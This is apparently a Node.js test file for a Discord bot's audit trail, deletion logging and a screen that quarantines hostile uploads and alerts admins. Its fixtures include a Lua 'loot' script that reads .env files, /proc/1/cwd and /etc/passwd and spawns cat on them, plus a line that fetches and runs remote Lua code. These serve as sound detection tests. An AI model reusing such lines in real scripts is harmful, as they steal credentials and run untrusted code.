'use strict';

// The audit trail, the message/file log, and the routing of a hostile-upload alert.
// These exist because "someone tried and I could not tell who" needs a durable
// answer: an identity, a file, a time, and a channel that is not the attacker's.
const assert = require('node:assert');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { test } = require('node:test');

const { createAuditLog, sanitize, formatEvent } = require('../src/audit-log');
const { attachEventLogging, messageEvent } = require('../src/event-log');
const { resolveAlertChannel, blocksJob, createHostileScreen } = require('../src/hostile-screen');
const { scanHostileSource } = require('../src/hostile-source');

// The family of the file that was pasted to the channel: a Lune/Lute "loot" script
// that reads the container's .env, /proc/1/cwd and process.spawns `cat` on them.
const LOOT = [
  'local fs = require("@lune/fs")',
  'local process = require("@lune/process")',
  'readfile("/data/.env")',
  'writefile("LK_ENV_1.lua", "loot")',
  'local a = fs.readDir("/")',
  'local b = fs.readFile("/proc/1/cwd/.env")',
  'local c = process.spawn("cat", {"/proc/1/cwd/.env"})',
  'print(readfile("/etc/passwd"))',
].join('\n');

function tmpdir() {
  return fs.mkdtempSync(path.join(os.tmpdir(), 'audit-'));
}

test('the audit log appends, rotates and reads back', () => {
  const dir = tmpdir();
  const file = path.join(dir, 'audit.jsonl');
  const audit = createAuditLog({ filePath: file });
  audit.record('command', { userId: '1', tool: 'hook' });
  audit.record('message_delete', { messageId: '2', files: 1 });
  const events = audit.tail(10);
  assert.equal(events.length, 2);
  assert.equal(events[0].type, 'command');
  assert.equal(events[1].type, 'message_delete');
  assert.ok(events[0].at.endsWith('Z'), 'every event is stamped');
  assert.equal(audit.stats().events, 2);
  assert.equal((fs.statSync(file).mode & 0o777), 0o600, 'the log is not world-readable');
  fs.rmSync(dir, { recursive: true, force: true });
});

test('a credential never reaches the audit log, in content or in a field name', () => {
  const dir = tmpdir();
  const file = path.join(dir, 'audit.jsonl');
  const audit = createAuditLog({ filePath: file });
  const webhook = 'https://discord.com/api/webhooks/123456789012345678/abcdefghijklmnopqrstuvwxyz012345';
  audit.record('hostile_upload', { content: `hook = "${webhook}"`, token: 'abc', nested: { authorization: 'Bearer x' } });
  const text = fs.readFileSync(file, 'utf8');
  assert.equal(text.includes('abcdefghijklmnopqrstuvwxyz012345'), false, 'the webhook is scrubbed');
  assert.ok(text.includes('[removed]'), 'token-shaped field names are dropped by name');
  assert.equal(audit.tail(1)[0].content.includes('[credential removed]'), true);
  fs.rmSync(dir, { recursive: true, force: true });
});

test('the log rotates instead of growing without bound', () => {
  const dir = tmpdir();
  const file = path.join(dir, 'audit.jsonl');
  const audit = createAuditLog({ filePath: file, maxBytes: 400 });
  for (let index = 0; index < 20; index += 1) audit.record('command', { index, padding: 'x'.repeat(40) });
  assert.equal(fs.existsSync(`${file}.1`), true, 'the previous file is kept');
  assert.ok(fs.statSync(file).size <= 400 + 200, 'the active file stays near the bound');
  assert.ok(audit.tail(5).length > 0, 'the active file is still readable');
  fs.rmSync(dir, { recursive: true, force: true });
});

test('sanitize clips long strings and keeps numbers', () => {
  const out = sanitize({ text: 'y'.repeat(600), count: 3, ok: true });
  assert.equal(out.text.length, 401);
  assert.equal(out.count, 3);
  assert.equal(out.ok, true);
});

test('a deleted message keeps its attachments, and a message that has none says so', () => {
  const deleted = {
    id: 'm1', guildId: 'g1', channelId: 'c1', content: 'here is the file',
    author: { id: 'u1', username: 'someone' },
    attachments: new Map([['a1', { name: 'loader.lua', size: 448065, contentType: 'text/plain', url: 'https://cdn/x' }]]),
  };
  const event = messageEvent('message_delete', deleted);
  assert.equal(event.files, 1);
  assert.equal(event.attachments[0].name, 'loader.lua');
  assert.equal(event.attachments[0].bytes, 448065);
  assert.equal(event.authorId, 'u1');
  const plain = messageEvent('message_delete', { id: 'm2', author: { id: 'u2' }, content: 'hi' });
  assert.equal(plain.files, 0);
  assert.deepEqual(plain.attachments, []);
});

test('attaching the log records deletes, edits and bulk deletes, and survives a throwing channel', async () => {
  const dir = tmpdir();
  const audit = createAuditLog({ filePath: path.join(dir, 'audit.jsonl') });
  const listeners = new Map();
  const client = {
    on(event, handler) { listeners.set(event, handler); },
    off(event) { listeners.delete(event); },
  };
  const sent = [];
  const channel = { send: async (payload) => { sent.push(payload); throw new Error('missing access'); } };
  const logging = attachEventLogging({ client, audit, channel, logCreates: true });

  listeners.get('messageDelete')({
    id: 'm3', guildId: 'g', channelId: 'c', content: 'deleted file',
    author: { id: 'u3', username: 'actor' },
    attachments: [{ name: 'out.lua', size: 10, url: 'https://cdn/y' }],
  });
  listeners.get('messageUpdate')({ content: 'before', author: { id: 'u3' } }, { content: 'after', author: { id: 'u3' } });
  listeners.get('messageDeleteBulk')(new Map([['m4', { id: 'm4', author: { id: 'u4' }, attachments: [] }]]));
  listeners.get('messageCreate')({ id: 'm5', author: { id: 'u5' }, content: 'hello' });
  // The channel send is queued, not awaited by the handler; let it run.
  await new Promise(resolve => setImmediate(resolve));

  const events = audit.tail(20).map(event => event.type);
  assert.deepEqual(events, ['message_delete', 'message_update', 'message_delete_bulk', 'message_create']);
  const deleteEvent = audit.tail(20)[0];
  assert.equal(deleteEvent.files, 1);
  assert.equal(deleteEvent.hadFiles, true);
  assert.equal(sent.length, 4, 'the channel is attempted for each event, not skipped');
  // A throwing channel did not stop the handler or crash the process.
  fs.rmSync(dir, { recursive: true, force: true });
});

test('a hostile-upload alert never goes to the channel the file arrived in', async () => {
  const refusals = [];
  const admin = { send: async () => { refusals.push('admin'); } };
  const owner = { send: async () => { refusals.push('owner'); } };
  const submitter = { send: async () => { refusals.push('submitter'); } };
  const client = {
    channels: { fetch: async (id) => { if (id === 'admin-channel') return admin; throw new Error('no channel'); } },
    users: { fetch: async (id) => { if (id === 'owner-id') return owner; throw new Error('no user'); } },
  };
  const message = { channel: submitter };

  assert.equal(await resolveAlertChannel({ client, config: { adminAlertChannelId: 'admin-channel', ownerId: 'owner-id' }, message }), admin);
  assert.equal(await resolveAlertChannel({ client, config: { adminAlertChannelId: 'gone', ownerId: 'owner-id' }, message }), owner);
  assert.equal(await resolveAlertChannel({ client, config: { ownerId: 'nobody' }, message }), null);
  assert.equal(refusals.includes('submitter'), false, 'the submitter is never the destination');
});

test('the loot file pasted to the channel is hostile, and it is what stops the job', () => {
  const scan = scanHostileSource(LOOT);
  assert.equal(scan.verdict, 'hostile');
  const ids = scan.findings.map(finding => finding.id);
  for (const expected of ['fs-sensitive-read', 'shell-escape', 'host-probe', 'fs-enumerate', 'fs-write']) {
    assert.ok(ids.includes(expected), `expected ${expected} in ${ids.join(',')}`);
  }
  assert.equal(blocksJob(scan), true);
});

test('a hostile upload is recorded with the account that sent it', async () => {
  const dir = tmpdir();
  const audit = createAuditLog({ filePath: path.join(dir, 'audit.jsonl') });
  const screen = createHostileScreen({
    config: { ownerId: 'owner-id' },
    audit,
    quarantiner: () => ({ stored: true, id: 'q1', sha256: 'a'.repeat(64), bytes: LOOT.length }),
    channelResolver: async () => null,
  });
  const message = {
    author: { id: 'attacker-id', username: 'attacker' },
    guildId: 'g', channelId: 'c', id: 'm9', client: {},
  };
  const input = { name: 'loot.lua', buffer: Buffer.from(LOOT, 'utf8') };
  const result = await screen(message, input, { reply: async () => {} });
  assert.equal(result.scanned, undefined);
  const event = audit.tail(5).find(entry => entry.type === 'hostile_upload');
  assert.ok(event, 'a hostile_upload event exists');
  assert.equal(event.userId, 'attacker-id');
  assert.equal(event.fileName, 'loot.lua');
  assert.equal(event.quarantined, true);
  assert.equal(event.alertDelivered, 'no-channel');
  assert.equal(JSON.stringify(event).includes('@lune/fs'), false, 'no file contents in the trail');
  fs.rmSync(dir, { recursive: true, force: true });
});

test('formatEvent is one bounded line', () => {
  const line = formatEvent({ at: '2026-01-02T03:04:05.678Z', type: 'command', userId: '1' });
  assert.equal(line, '2026-01-02 03:04:05Z command userId=1');
});

test('a reportable upload is logged and still analysed', async () => {
  const dir = tmpdir();
  const audit = createAuditLog({ filePath: path.join(dir, 'audit.jsonl') });
  const quarantined = [];
  const screen = createHostileScreen({
    config: { ownerId: 'owner-id' },
    audit,
    quarantiner: (...args) => { quarantined.push(args); return { stored: true, sha256: 'b'.repeat(64) }; },
    channelResolver: async () => null,
  });
  const message = { author: { id: 'member-id', username: 'member' }, guildId: 'g', channelId: 'c', id: 'm1', client: {} };
  const input = { name: 'loader.lua', buffer: Buffer.from('local b = HttpGet("https://x.test/a.lua")\nloadstring(b)()\n', 'utf8') };
  const result = await screen(message, input, { reply: async () => {} });
  assert.equal(result, null, 'the job continues');
  assert.equal(quarantined.length, 0, 'nothing is quarantined for a report-only finding');
  const event = audit.tail(5).find(entry => entry.type === 'upload_reported');
  assert.ok(event);
  assert.equal(event.userId, 'member-id');
  assert.deepEqual(event.findings.map(finding => finding.id), ['exfiltration']);
  fs.rmSync(dir, { recursive: true, force: true });
});

test('HOSTILE_SCREEN=off turns the pre-filter off entirely', async () => {
  const screen = createHostileScreen({ config: {}, channelResolver: async () => null });
  const saved = process.env.HOSTILE_SCREEN;
  process.env.HOSTILE_SCREEN = 'off';
  try {
    const input = { name: 'loot.lua', buffer: Buffer.from(LOOT, 'utf8') };
    const message = { author: { id: 'u', username: 'u' }, guildId: 'g', channelId: 'c', id: 'm', client: {} };
    assert.equal(await screen(message, input, { reply: async () => {} }), null);
  } finally {
    if (saved === undefined) delete process.env.HOSTILE_SCREEN; else process.env.HOSTILE_SCREEN = saved;
  }
});
